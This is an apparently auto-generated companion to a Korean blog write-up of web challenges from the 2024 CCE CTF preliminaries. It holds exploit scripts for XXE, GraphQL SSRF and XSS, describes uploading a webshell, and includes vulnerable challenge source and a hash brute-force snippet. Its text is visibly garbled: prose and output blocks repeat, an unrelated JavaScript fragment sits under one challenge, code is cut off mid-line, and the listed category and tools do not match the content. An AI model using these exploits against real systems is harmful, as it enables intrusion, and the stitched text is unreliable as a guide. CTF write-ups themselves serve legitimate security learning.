# 2024 CCE CTF Preliminaries Web All Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EB6050659C53FF2B`
> Repository: url/one3147-tistory-com-67bf05a99c
> Original path: https://one3147.tistory.com/84
> Source: https://one3147.tistory.com/84
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

0xOne 2024. 8. 5. 10:08 System - START System - END 이번 주말에 CCE를 즐겨줬다. 웹 문제가 생각보다 많아서 당황했는데.. 결과적으로 6문제 중에 4문제를 솔브했다. 다 풀진 못했지만 학생부에서 웹 최다 솔브 였기에 기분이 좋았고, 결과적으로 2등이라는 나쁘지 않은 예선 성적을 거둬서 기분이 좋았다. 갠적으로 1등 노려보고 싶었는데, 1등이 디미고 연합 팀이었다. 아마 본선가도 저 팀이 1등할거같은 느낌적인 느낌이다. 아무튼간에 web 라이트업 작성해보겠다.

## Concept

0xOne 2024. 8. 5. 10:08 System - START System - END 이번 주말에 CCE를 즐겨줬다. 웹 문제가 생각보다 많아서 당황했는데.. 결과적으로 6문제 중에 4문제를 솔브했다. 다 풀진 못했지만 학생부에서 웹 최다 솔브 였기에 기분이 좋았고, 결과적으로 2등이라는 나쁘지 않은 예선 성적을 거둬서 기분이 좋았다. 갠적으로 1등 노려보고 싶었는데, 1등이 디미고 연합 팀이었다. 아마 본선가도 저 팀이 1등할거같은 느낌적인 느낌이다. 아무튼간에 web 라이트업 작성해보겠다.

## Objective

Reproduce the documented solution for 2024 CCE CTF Preliminaries Web All Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Time Travel
- Internal Inspection
- Internal Inspection** (command 2)
- Hallucination

## Tools

netcat, python, file, john

## Phases

### analysis: **Time Travel**

이건 뭘 알려주려고 만든 문제인 지 이해가 안되는 문제인데.. 그냥 이거 돌려서 나오는 유니코드 문자 중에 몇개 골라서 보내주면 passcord 검증이 통과가 된다. 문제 자체가 간단하고 최다 솔브 문제라 자세하게 적지 않겠다. gg

### analysis: **Internal Inspection**

Python으로 XML을 파싱해서 Excel파일로 리턴해주는 서버였다. 이때 XXE 공격을 통해 /flag를 leak하면 되는 문제 였는데, SYSTEM이 막혀있었다. 이를 우회하기 위해 우리 팀은 PUBLIC 문법을 사용했다. PUBLIC으로 외부 객체를 참조해서 username에 삽입하는 xml 코드인데, 이거 실행하면 로컬 a.xlsx에 플래그가 생긴다. gg

```python
from flask import Flask, render_template, request, send_file
from flask_sqlalchemy import SQLAlchemy
from lxml import etree
import pandas as pd
import io, os

app = Flask(__name__)
app.config['SQLALCHEMY_DATABASE_URI'] = f'sqlite:///{os.path.dirname(__file__)}/instance/members.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
db = SQLAlchemy(app)

class Member(db.Model):
    __tablename__ = 'members'
    
    id = db.Column(db.Integer, primary_key=True)
    name = db.Column(db.String(100), nullable=False)
    address = db.Column(db.String(200))
    company = db.Column(db.String(100))
    job = db.Column(db.String(100))
    email = db.Column(db.String(100))
    username = db.Column(db.String(50))

class Pay(db.Model):
    __tablename__ = 'pay'
    
    id = db.Column(db.Integer, primary_key=True)
    uuid = db.Column(db.String(36))
    name = db.Column(db.String(100))
    team = db.Column(db.String(100))
    salary = db.Column(db.Integer)

class Notice(db.Model):
    __tablename__ = 'notice'
    
    id = db.Column(db.Integer, primary_key=True)
    title = db.Column(db.String(100))
    content = db.Column(db.String(500))
    date = db.Column(db.Date)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/member')
def member():
    members = Member.query.all()
    return render_template('member.html', members=members)

@app.route('/pay')
def pay():
    pays = Pay.query.all()
    return render_template('pay.html', pays=pays)

@app.route('/notice', methods=['GET'])
def notice():
    search_query = request.args.get('q', '').strip().lower()

    if search_query:
        filtered_notices = Notice.query.filter(Notice.title.ilike(f'%{search_query}%')).all()
        if filtered_notices:
            return render_template('notice_list.html', filtered_notices=filtered_notices, search_query=search_query)
        else:
            return render_template('notice_list.html', no_data=True, search_query=search_query)
    else:
        notices = Notice.query.all()
        return render_template('notice_list.html', notices=notices)

@app.route('/notice/')
def notice_detail(notice_id):
    notice = Notice.query.get(notice_id)
    return render_template('notice_detail.html', notice=notice)

@app.route('/download', methods=['POST'])
def download():
    xml_file = request.files['file']
    xml_data = xml_file.read()
    xml_data = xml_data.decode('UTF-8')
    xml_data = xml_data.replace("SYSTEM", "system")
    xml_data = xml_data.encode('UTF-8')
    
    parser = etree.XMLParser(encoding='UTF-8')
    try:
        root = etree.fromstring(xml_data, parser=parser)
    except:
        root = etree.fromstring("fail", parser=parser)
    
    data = []
    try:
        for member in root.findall('member'):
            name = member.find('name').text
            address = member.find('address').text
            company = member.find('company').text
            job = member.find('job').text
            email = member.find('email').text
            username = member.find('username').text
            data.append([name, address, company, job, email, username])
        
        df = pd.DataFrame(data, columns=['Name', 'Address', 'Company', 'Job', 'Email', 'Username'])
        
        output = io.BytesIO()
        df.to_excel(output, index=False, engine='openpyxl')
        output.seek(0)
    except:
        output = str()
    
    return send_file(output, as_attachment=True, mimetype='application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', download_name='members.xlsx')

@app.route('/pay_download', methods=['POST'])
def pay_download():
    pays = Pay.query.all()
    df = pd.DataFrame([(pay.uuid, pay.name, pay.team, pay.salary) for pay in pays], columns=['UUID', 'Name', 'Team', 'Salary'])
    
    output = io.BytesIO()
    df.to_excel(output, index=False, engine='openpyxl')
    output.seek(0)
    
    return send_file(output, as_attachment=True, mimetype='application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', download_name='pays.xlsx')

if __name__ == '__main__':
    app.run(debug=False, host='0.0.0.0', port=5000)
```

### analysis: **Internal Inspection** (command 2)

Python으로 XML을 파싱해서 Excel파일로 리턴해주는 서버였다. 이때 XXE 공격을 통해 /flag를 leak하면 되는 문제 였는데, SYSTEM이 막혀있었다. 이를 우회하기 위해 우리 팀은 PUBLIC 문법을 사용했다. PUBLIC으로 외부 객체를 참조해서 username에 삽입하는 xml 코드인데, 이거 실행하면 로컬 a.xlsx에 플래그가 생긴다. gg

```python
import requests

xml = """ ]>

    
        John Doe
        123 Main St
        Acme Corp
        zz
        johndoe@example.com
        &asd;
    

"""

res = requests.post("http://{target_ip}:8580/download", files={"file": xml})
open("a.xlsx", "wb").write(res.content)
```

### analysis: **Hallucination**

Graphql을 쓸 수 있게 해놨는데, 이렇게 마음대로 쿼리를 날려볼 수 있었다. 위와 같이 Query타입 데이터 검색해보면 , POSTER, getKey, Secret이 보인다. 딱봐도 Secret에 뭔가 있을 거 같은데, 데이터 형식 맞춰서 조회해보면 로컬에서만 볼 수 있다고 한다. 뭔가 다른 정보가 더 있어야 할 것 같아 POSTER, getKey를 조회해보면, getKey도 마찬가지로 로컬에서만 볼 수 있다고 뜨고, POSTER은 /WANTED로 가보라고 한다. /WANTED로 가보면, 이런식으로 현상수배 포스터가 하나 뜬다. 포트 3000 말고는 딱히 얻을 게 없어 보이는데.. 로컬에서 요청을 보내기 위한 방법을 찾기 위해 Mutation을 조회해보았다. 이런식으로 이상한 정보가 엄청 뜬다. 하나하나 조회해보는 파이썬 코드 짜서 돌려주면, 이런식으로 MirRor에만 뭔가 응답이 다른 걸 볼 수 있다. 참고로 해당 쿼리는 Mirror 계열 데이터를 조회하기 위한 쿼리 형식이다

```python
import requests

k = [
    "mirror",
    "mirroR",
    "mirrOr",
    "mirrOR",
    "mirRor",
    "mirRoR",
    "mirROr",
    "mirROR",
    "miRror",
    "miRroR",
    "miRrOr",
    "miRrOR",
    "miRRor",
    "miRRoR",
    "miRROr",
    "miRROR",
    "mIrror",
    "mIrroR",
    "mIrrOr",
    "mIrrOR",
    "mIrRor",
    "mIrRoR",
    "mIrROr",
    "mIrROR",
    "mIRror",
    "mIRroR",
    "mIRrOr",
    "mIRrOR",
    "mIRRor",
    "mIRRoR",
    "mIRROr",
    "mIRROR",
    "Mirror",
    "MirroR",
    "MirrOr",
    "MirrOR",
    "MirRor",
    "MirRoR",
    "MirROr",
    "MirROR",
    "MiRror",
    "MiRroR",
    "MiRrOr",
    "MiRrOR",
    "MiRRor",
    "MiRRoR",
    "MiRROr",
    "MiRROR",
    "MIrror",
    "MIrroR",
    "MIrrOr",
    "MIrrOR",
    "MIrRor",
    "MIrRoR",
    "MIrROr",
    "MIrROR",
    "MIRror",
    "MIRroR",
    "MIRrOr",
    "MIRrOR",
    "MIRRor",
    "MIRRoR",
    "MIRROr",
    "MIRROR",
]

for kk in k:
    r = requests.post(
        "http://{target_ip}/graphql",
        json={
            "query": 'mutation{HERE(url:"http://127.0.0.1/graphql?query={getKey}&a=",method:"POST",port:0)}'.replace("HERE", kk),
            "variables": None,
        },
    )

    print(r.text)
```

**Expected:** {__type (name: "Query") {name <REDACTED_FLAG>}}
...
{
  "data": {
    "Secret": "You can see me local!"
  }
}
...
{__type (name: "Mutation") {name <REDACTED_FLAG>}}
...
{
  "data": {
    "__type": {
      "name": "Mutation",
      "fields": [
        {
          "name": "mirror"
        },
        {
          "name": "mirroR"
        },
        {
          "name": "mirrOr"
        },
        {
          "name": "mirrOR"
        },
        {
          "name": "mirRor"
        },
        {
          "name": "mirRoR"
        },
        {
          "name": "mirROr"
        },
        {
          "name": "mirROR"
        },
        {
          "name": "miRror"
        },
        {
          "name": "miRroR"
        },
        {
          "name": "miRrOr"
        },
        {
          "name": "miRrOR"
        },
        {
          "name": "miRRor"
        },
        {
          "name": "miRRoR"
        },
        {
          "name": "miRROr"
        },
        {
          "name": "miRROR"
        },
        {
          "name": "mIrror"
        },
        {
          "name": "mIrroR"
        },
        {
          "name": "mIrrOr"
        },
        {
    
...
{"data":{"mIRRoR":"Am I Re

### analysis: **Hallucination** (command 2)

Graphql을 쓸 수 있게 해놨는데, 이렇게 마음대로 쿼리를 날려볼 수 있었다. 위와 같이 Query타입 데이터 검색해보면 , POSTER, getKey, Secret이 보인다. 딱봐도 Secret에 뭔가 있을 거 같은데, 데이터 형식 맞춰서 조회해보면 로컬에서만 볼 수 있다고 한다. 뭔가 다른 정보가 더 있어야 할 것 같아 POSTER, getKey를 조회해보면, getKey도 마찬가지로 로컬에서만 볼 수 있다고 뜨고, POSTER은 /WANTED로 가보라고 한다. /WANTED로 가보면, 이런식으로 현상수배 포스터가 하나 뜬다. 포트 3000 말고는 딱히 얻을 게 없어 보이는데.. 로컬에서 요청을 보내기 위한 방법을 찾기 위해 Mutation을 조회해보았다. 이런식으로 이상한 정보가 엄청 뜬다. 하나하나 조회해보는 파이썬 코드 짜서 돌려주면, 이런식으로 MirRor에만 뭔가 응답이 다른 걸 볼 수 있다. 참고로 해당 쿼리는 Mirror 계열 데이터를 조회하기 위한 쿼리 형식이다

```python
// handle the case where we change protocol from https to http or vice versa
if (request.uri.protocol !== uriPrev.protocol) {
  delete request.agent
}
```

**Expected:** {__type (name: "Query") {name <REDACTED_FLAG>}}
...
{
  "data": {
    "Secret": "You can see me local!"
  }
}
...
{__type (name: "Mutation") {name <REDACTED_FLAG>}}
...
{
  "data": {
    "__type": {
      "name": "Mutation",
      "fields": [
        {
          "name": "mirror"
        },
        {
          "name": "mirroR"
        },
        {
          "name": "mirrOr"
        },
        {
          "name": "mirrOR"
        },
        {
          "name": "mirRor"
        },
        {
          "name": "mirRoR"
        },
        {
          "name": "mirROr"
        },
        {
          "name": "mirROR"
        },
        {
          "name": "miRror"
        },
        {
          "name": "miRroR"
        },
        {
          "name": "miRrOr"
        },
        {
          "name": "miRrOR"
        },
        {
          "name": "miRRor"
        },
        {
          "name": "miRRoR"
        },
        {
          "name": "miRROr"
        },
        {
          "name": "miRROR"
        },
        {
          "name": "mIrror"
        },
        {
          "name": "mIrroR"
        },
        {
          "name": "mIrrOr"
        },
        {
    
...
{"data":{"mIRRoR":"Am I Re

### analysis: **Information Leak**

아니 이게 문제..자체는 재밌는데 게싱 성향이 좀.. 강했다.. 블랙 박스기도 하고, 좀 유추해야하는 게 있었다. 암튼 풀이를 해보자면, 이런식으로 피싱 사이트가 있었고, 아이디 비밀번호를 입력하면 id.txt , pw.txt에 저장되는 피싱 사이트였다. 프론트쪽 코드를 뜯어보면 대강 save.php에 인자 값을 넘겨서 하는 거였는데,, 이게 문제였다. 여기서 뭐 더할 수 있는 게 없었다. 소스코드도 없고,아는 게 없다보니 초반에 잠깐 삽질하고 버려놨다가 다시 본 문제 였는데.. 뭐라도 정보를 얻어보기 위해 대충 두드려보던 중에 admin.php가 있다는 것을 알게 되었다. (게싱..인줄 알았으나 인텐풀이 알게됨) 우연히 알게된 인텐풀이, 진짜 있었네; 관찰력 이슈.. admin.php에 접근해보면, 원래는 redirection 됐는데, save.php에서 session과 함께 hidden_navigate=1을 넘겨주면 admin session을 얻을 수 있었다. 로직은 뜯어봐야

**Expected:** $(document).ready(function() { 
            $('#downloadBtn').click(function () {
                var postData = {
                    filename: "leak.xlsx",
                    contentA : "id.txt",
                    contentB : "pw.txt"
                };

                $.ajax({
                    type: "POST",
                    url: "./download.php",
                    data: postData,
                    xhrFields: {
                        responseType: 'blob'
                    },
                    success: function(response, status, xhr) {
                        var blob = new Blob([response], { type: xhr.getResponseHeader('Content-Type') });
                        var link = document.createElement('a');
                        link.href = window.URL.createObjectURL(blob);
                        link.download = "leak.xlsx";
                        link.click();
                    },
                    error: function(xhr, status, error) {
          
...
<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $file = $_FILES['file'];

    $clientIp = $_SERVER['REMOTE_ADDR'];
    $ipBasedDir = __DIR__ . '/uploads/' . str_replace('.', '_', $clientIp

### analysis: **CCE Air Flight**

뭔 php로 mvc 패턴을 비슷하게 구현해놨다. 접속해보면 이렇게 항공권 예약할 수 있는데, 대강 분석해보면 있는 기능이 로그인&회원가입 / 항공권 검색 / 항공권 구매 / 항공권 구입 문의 가 있었고, internal network에선 문의사항을 확인해주는 봇이 있었다. 일단 파일 업로드 자체에서 tmp_name으로 확장자 검사를 해주고 있었는데.. 여기서 새로운 사실을 알게 됐다. 이렇게 검사해주고 있었는데, 이때 와 의 finfo기반 Mimetype이 달랐던 거시다 ㄷㄷ ㄷㄷㄷㄷㄷㄷ 이것 때문에 <?= system 형식의 웹쉘을 업로드하면 업로드가 가능했다. 문제는 filepath를 알수가 없다는 거였는데.. 이걸 xss를 통해서 해결할 수 있었다. bot에 문의를 하게 되면 이렇게 $fileInfo로 path를 출력해줬기 때문에, xss를 트리거할 수 있다면 업로드된 웹 쉘의 경로를 webhook을 통해 가져올 수 있었다. 문제는 xss였는데, title과 content가 이

```bash
$finfo = new finfo(FILEINFO_MIME_TYPE);
            $allowExtension = array_search($finfo->file($_FILE['tmp_name']), $this->allowExtension, true);
            $blockedExtension = array_search($finfo->file($_FILE['tmp_name']), $this->blockedExtension, true);
```

**Expected:** secu 💡   ~/PhpstormProjects/TestBuild  php curl_php.php 
The MIME type of the file is: text/plain%                                                                                                                                                                        secu 💡   ~/PhpstormProjects/TestBuild  php curl_php.php
The MIME type of the file is: text/x-php
...
if ($REQUEST_METHOD === 'GET') {
    if ($_SESSION['role'] === 'admin' && $_GET['cf_uid'] !== null) {
        $result = $customerService->callGetCustomerService($_GET['cf_uid']);

        if (empty($result)) {
            header("HTTP/1.1 404 Not Found");
            die("location.replace('/index.php'); ");
        } else {
            header("HTTP/1.1 200 OK");
        }

        $fileInfo = $fileUpload->callGetInformationOfFile($result['fuid'], $result['user_uid']);
        ?>

        
        
            
                
                    <?=$configObjec

### analysis: **CCE Air Flight** (command 2)

뭔 php로 mvc 패턴을 비슷하게 구현해놨다. 접속해보면 이렇게 항공권 예약할 수 있는데, 대강 분석해보면 있는 기능이 로그인&회원가입 / 항공권 검색 / 항공권 구매 / 항공권 구입 문의 가 있었고, internal network에선 문의사항을 확인해주는 봇이 있었다. 일단 파일 업로드 자체에서 tmp_name으로 확장자 검사를 해주고 있었는데.. 여기서 새로운 사실을 알게 됐다. 이렇게 검사해주고 있었는데, 이때 와 의 finfo기반 Mimetype이 달랐던 거시다 ㄷㄷ ㄷㄷㄷㄷㄷㄷ 이것 때문에 <?= system 형식의 웹쉘을 업로드하면 업로드가 가능했다. 문제는 filepath를 알수가 없다는 거였는데.. 이걸 xss를 통해서 해결할 수 있었다. bot에 문의를 하게 되면 이렇게 $fileInfo로 path를 출력해줬기 때문에, xss를 트리거할 수 있다면 업로드된 웹 쉘의 경로를 webhook을 통해 가져올 수 있었다. 문제는 xss였는데, title과 content가 이

```bash
$title = $inputFilterObj->clean($title, 'string');
        $content = $inputFilterObj->clean($content, 'string');

         public function clean($source, $type = 'string')
    {
        $type = ucfirst(strtolower($type));

        if ($type === 'Array') {
            return (array)$source;
        }

        if ($type === 'Raw') {
            return $source;
        }

        if (\is_array($source)) {
            $result = [];

            foreach ($source as $key => $value) {
                $result[$key] = $this->clean($value, $type);
            }

            return $result;
        }

        if (\is_object($source)) {
            foreach (get_object_vars($source) as $key => $value) {
                $source->$key = $this->clean($value, $type);
            }

            return $source;
        }

        $method = 'clean' . $type;

        if (method_exists($this, $method)) {
            return $this->$method((string)$source);
        }

        // Unknown filter method
        if (is_string($source) && !empty($source)) {
            // Filter source for XSS and other 'bad' code etc.
            return $this->cleanString($source);
        }

        // Not an array or string... return the passed parameter
        return $source;
    }

        private function cleanString($source)
    {
        return $this->containsXSSKeyword($this->remove($source));
    }

        protected function containsXSSKeyword($string)
    {
        $keywords = [
            'location.' => "/location\.[^;]*;/i",
            'document.' => "/document\.[^;]*;/i",
            'eventHandler' => "/on[a-z]+=[^;]*;/"
        ];

        foreach ($keywords as $keyword => $replacement) {
            $string = preg_replace("$replacement", "", $string);
        }
        return $string;
    }
```

**Expected:** secu 💡   ~/PhpstormProjects/TestBuild  php curl_php.php 
The MIME type of the file is: text/plain%                                                                                                                                                                        secu 💡   ~/PhpstormProjects/TestBuild  php curl_php.php
The MIME type of the file is: text/x-php
...
if ($REQUEST_METHOD === 'GET') {
    if ($_SESSION['role'] === 'admin' && $_GET['cf_uid'] !== null) {
        $result = $customerService->callGetCustomerService($_GET['cf_uid']);

        if (empty($result)) {
            header("HTTP/1.1 404 Not Found");
            die("location.replace('/index.php'); ");
        } else {
            header("HTTP/1.1 200 OK");
        }

        $fileInfo = $fileUpload->callGetInformationOfFile($result['fuid'], $result['user_uid']);
        ?>

        
        
            
                
                    <?=$configObjec

### analysis: **CCE Air Flight** (command 3)

뭔 php로 mvc 패턴을 비슷하게 구현해놨다. 접속해보면 이렇게 항공권 예약할 수 있는데, 대강 분석해보면 있는 기능이 로그인&회원가입 / 항공권 검색 / 항공권 구매 / 항공권 구입 문의 가 있었고, internal network에선 문의사항을 확인해주는 봇이 있었다. 일단 파일 업로드 자체에서 tmp_name으로 확장자 검사를 해주고 있었는데.. 여기서 새로운 사실을 알게 됐다. 이렇게 검사해주고 있었는데, 이때 와 의 finfo기반 Mimetype이 달랐던 거시다 ㄷㄷ ㄷㄷㄷㄷㄷㄷ 이것 때문에 <?= system 형식의 웹쉘을 업로드하면 업로드가 가능했다. 문제는 filepath를 알수가 없다는 거였는데.. 이걸 xss를 통해서 해결할 수 있었다. bot에 문의를 하게 되면 이렇게 $fileInfo로 path를 출력해줬기 때문에, xss를 트리거할 수 있다면 업로드된 웹 쉘의 경로를 webhook을 통해 가져올 수 있었다. 문제는 xss였는데, title과 content가 이

```python
protected function cleanTags($source)
    {
        // First, pre-process this for illegal characters inside attribute values
        $source = $this->escapeAttributeValues($source);

        // In the beginning we don't really have a tag, so everything is postTag
        $preTag = null;
        $postTag = $source;
        $currentSpace = false;

        // Setting to null to deal with undefined variables
        $attr = '';

        // Is there a tag? If so it will certainly start with a '');

            // Check for mal-formed tag where we have a second ''
            $nextOpenTag = (StringHelper::strlen($postTag) > $tagOpenStart) ? StringHelper::strpos($postTag, 'blockedTags)) && $this->xssAuto)
            ) {
                $postTag = StringHelper::substr($postTag, ($tagLength + 2));
                $tagOpenStart = StringHelper::strpos($postTag, '<');

                // Strip tag
                continue;
            }

            /*
             * Time to grab any attributes from the tag... need this section in
             * case attributes have spaces in the values.
             */
            while ($currentSpace !== false) {
                $attr = '';
                $fromSpace = StringHelper::substr($tagLeft, ($currentSpace + 1));
                $nextEqual = StringHelper::strpos($fromSpace, '=');
                $nextSpace = StringHelper::strpos($fromSpace, ' ');
                $openQuotes = StringHelper::strpos($fromSpace, '"');
                $closeQuotes = StringHelper::strpos(StringHelper::substr($fromSpace, ($openQuotes + 1)), '"') + $openQuotes + 1;

                $startAtt = '';
                $startAttPosition = 0;

                // Find position of equal and open quotes ignoring
                if (preg_match('#\s*=\s*\"#', $fromSpace, $matches, \PREG_OFFSET_CAPTURE)) {
                    // We have found an attribute, convert its byte position to a UTF-8 string length, using non-multibyte substr()
                    $stringBeforeAttr = substr($fromSpace, 0, $matches[0][1]);
                    $startAttPosition = Strin
```

**Expected:** secu 💡   ~/PhpstormProjects/TestBuild  php curl_php.php 
The MIME type of the file is: text/plain%                                                                                                                                                                        secu 💡   ~/PhpstormProjects/TestBuild  php curl_php.php
The MIME type of the file is: text/x-php
...
if ($REQUEST_METHOD === 'GET') {
    if ($_SESSION['role'] === 'admin' && $_GET['cf_uid'] !== null) {
        $result = $customerService->callGetCustomerService($_GET['cf_uid']);

        if (empty($result)) {
            header("HTTP/1.1 404 Not Found");
            die("location.replace('/index.php'); ");
        } else {
            header("HTTP/1.1 200 OK");
        }

        $fileInfo = $fileUpload->callGetInformationOfFile($result['fuid'], $result['user_uid']);
        ?>

        
        
            
                
                    <?=$configObjec

### analysis: **CCEMAscript**

CCE 청소년부의 마지막 문제이자 성인부와 겹친 문제다. 내가 제일 싫어하는.. XSS 계열 문제이기도 하다. 이건 내가 봤어도 못 풀었을 것 같은데.. Discord에 업로드된 풀이를 보고 설명해보겠다. 이게 익스코드고, 로직은 대충 save.php view.php 일단 익스코드의 핵심은 해당 부분이다. name과 desc 파라미터를 넘겨주는데, 이게 HTML 템플릿에서 렌더링 될 때 name이 이런식으로 렌더링 되기 때문에, 익스 코드에 있는 ");<!--<script\n 를 삽입하게 되면, console.log("Initalized: ");<!--<script 가 된다. 이때, 닫는 태그를 무효화 하고, 답변 진심으로 감사드립니다.. ..가 아니라 미친 트릭이었다. Script data double escaped state? 처음 들었는데 이런 미친 트릭이 있을줄은 몰랐다.. 아무튼 <!--<script는 닫는 태그를 무효화 한 것이 아니라 트릭으로 새로 태그 열어서 nonce

```python
import requests

headers = {
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'Accept-Language': 'ko,en-US;q=0.9,en;q=0.8,zh-TW;q=0.7,zh-CN;q=0.6,zh;q=0.5,fr;q=0.4',
    'Cache-Control': 'max-age=0',
    'Connection': 'keep-alive',
    'Content-Type': 'application/x-www-form-urlencoded',
    'Origin': 'http://{target_ip}:27221',
    'Referer': 'http://{target_ip}:27221/',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36',
}

data = {
    'color': 'blue',
    'name': '");-->',
}

response = requests.post('http://{target_ip}:27221/save.php', headers=headers, data=data, verify=False)
print(response)
print(response.headers)
print(response.text)
```

**Expected:** alert('$message'); location.href='/';");
}

function post($name, $default = "") {
    $value = empty($_POST[$name]) ? $default  : $_POST[$name];

    $value = "$value";
    if (strpos($value, '*') !== FALSE) {
        die(":)");
    }
    return $value;
}

$color = post("color", "dark");
$name = post("name");
$desc = post("desc");
$nonce = md5(random_bytes(32));

if(strlen($color) > 9 || strlen($name) > 16 || strlen($desc) > 300)
    err();

$file_id = md5(random_bytes(32).$name.$desc);
$file_name = md5($file_id);
$sensitive_file_name = md5(md5($salt_prefix.$file_id.$salt_suffix));

$nonce = bin2hex($nonce);
$color = bin2hex($color);
$name = bin2hex($name);
$desc = bin2hex($desc);

$save_contents = "$nonce|$color|$name|$desc";

file_put_contents("../data/$file_name", $save_contents);
file_put_contents("../sensitive/$sensitive_file_name", $save_contents);
?>

    alert("Successfully save
...
<?php
require "config.php";

$file_id = $_GET["file_id"];
$file_name = md5($file_id);

$file_content = @file_get_contents("../data/$file_name");

if(!$file_content) die();

list($nonce, $color, $

### analysis: **CCEMAscript** (command 2)

CCE 청소년부의 마지막 문제이자 성인부와 겹친 문제다. 내가 제일 싫어하는.. XSS 계열 문제이기도 하다. 이건 내가 봤어도 못 풀었을 것 같은데.. Discord에 업로드된 풀이를 보고 설명해보겠다. 이게 익스코드고, 로직은 대충 save.php view.php 일단 익스코드의 핵심은 해당 부분이다. name과 desc 파라미터를 넘겨주는데, 이게 HTML 템플릿에서 렌더링 될 때 name이 이런식으로 렌더링 되기 때문에, 익스 코드에 있는 ");<!--<script\n 를 삽입하게 되면, console.log("Initalized: ");<!--<script 가 된다. 이때, 닫는 태그를 무효화 하고, 답변 진심으로 감사드립니다.. ..가 아니라 미친 트릭이었다. Script data double escaped state? 처음 들었는데 이런 미친 트릭이 있을줄은 몰랐다.. 아무튼 <!--<script는 닫는 태그를 무효화 한 것이 아니라 트릭으로 새로 태그 열어서 nonce

```python
import hashlib
import itertools
target_hash = "e3f2b29be507c1338b025caf3378af55a0003e25"
charset = '0123456789abcdefghijklmnopqrstuvwxyz'
for combination in itertools.product(charset, repeat=6):
    test_string = "3c08912" + ''.join(combination)
    sha1_hash = hashlib.sha1(test_string.encode()).hexdigest()
    
    if sha1_hash == target_hash:
        print(f"hash : {test_string}")
        break
```

**Expected:** alert('$message'); location.href='/';");
}

function post($name, $default = "") {
    $value = empty($_POST[$name]) ? $default  : $_POST[$name];

    $value = "$value";
    if (strpos($value, '*') !== FALSE) {
        die(":)");
    }
    return $value;
}

$color = post("color", "dark");
$name = post("name");
$desc = post("desc");
$nonce = md5(random_bytes(32));

if(strlen($color) > 9 || strlen($name) > 16 || strlen($desc) > 300)
    err();

$file_id = md5(random_bytes(32).$name.$desc);
$file_name = md5($file_id);
$sensitive_file_name = md5(md5($salt_prefix.$file_id.$salt_suffix));

$nonce = bin2hex($nonce);
$color = bin2hex($color);
$name = bin2hex($name);
$desc = bin2hex($desc);

$save_contents = "$nonce|$color|$name|$desc";

file_put_contents("../data/$file_name", $save_contents);
file_put_contents("../sensitive/$sensitive_file_name", $save_contents);
?>

    alert("Successfully save
...
<?php
require "config.php";

$file_id = $_GET["file_id"];
$file_name = md5($file_id);

$file_content = @file_get_contents("../data/$file_name");

if(!$file_content) die();

list($nonce, $color, $

## Source

- Repository: `url/one3147-tistory-com-67bf05a99c`
- Path: `https://one3147.tistory.com/84`
- Commit: ``
- URL: https://one3147.tistory.com/84

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
